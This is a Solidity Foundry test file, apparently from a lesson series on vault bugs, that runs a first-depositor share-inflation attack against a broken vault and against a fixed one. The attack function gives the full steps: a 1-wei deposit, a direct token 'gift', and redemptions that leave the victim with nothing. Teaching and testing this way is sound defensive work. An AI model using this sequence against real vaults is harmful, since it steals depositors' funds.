// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {Test} from "forge-std/Test.sol";
import {Token} from "../src/Token.sol";
import {Vault, BrokenVault, FixedVault} from "../src/08-ShareInflation.sol";

contract ShareInflationTest is Test {
    Token private token = new Token();
    address private thief = makeAddr("thief");
    address private victim = makeAddr("victim");

    /// Returns what both have in the end. Both start with about 1000 tokens.
    function attack(Vault vault) private returns (uint256 thiefHas, uint256 victimHas) {
        token.mint(thief, 1000 ether + 1);
        token.mint(victim, 1000 ether);

        vm.startPrank(thief);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(1); // the first depositor, with the smallest amount there is
        token.transfer(address(vault), 1000 ether); // a gift, so every share gets very expensive

        vm.startPrank(victim);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(1000 ether);
        vault.redeem(vault.balanceOf(victim));

        vm.startPrank(thief);
        vault.redeem(vault.balanceOf(thief));
        return (token.balanceOf(thief), token.balanceOf(victim));
    }

    function test_broken_vault_gives_1000_tokens_of_the_victim_to_the_thief() public {
        (uint256 thiefHas, uint256 victimHas) = attack(new BrokenVault(token));
        assertEq(victimHas, 0);
        assertEq(thiefHas, 2000 ether + 1);
        emit log_named_decimal_uint("stolen tokens", thiefHas - 1000 ether - 1, 18);
    }

    function test_fixed_vault_makes_the_thief_pay_for_the_gift() public {
        (uint256 thiefHas, uint256 victimHas) = attack(new FixedVault(token));
        assertGt(victimHas, 999 ether);
        assertLt(thiefHas, 501 ether);
        emit log_named_decimal_uint("tokens the thief lost", 1000 ether + 1 - thiefHas, 18);
        emit log_named_decimal_uint("tokens the victim lost", 1000 ether - victimHas, 18);
    }
}
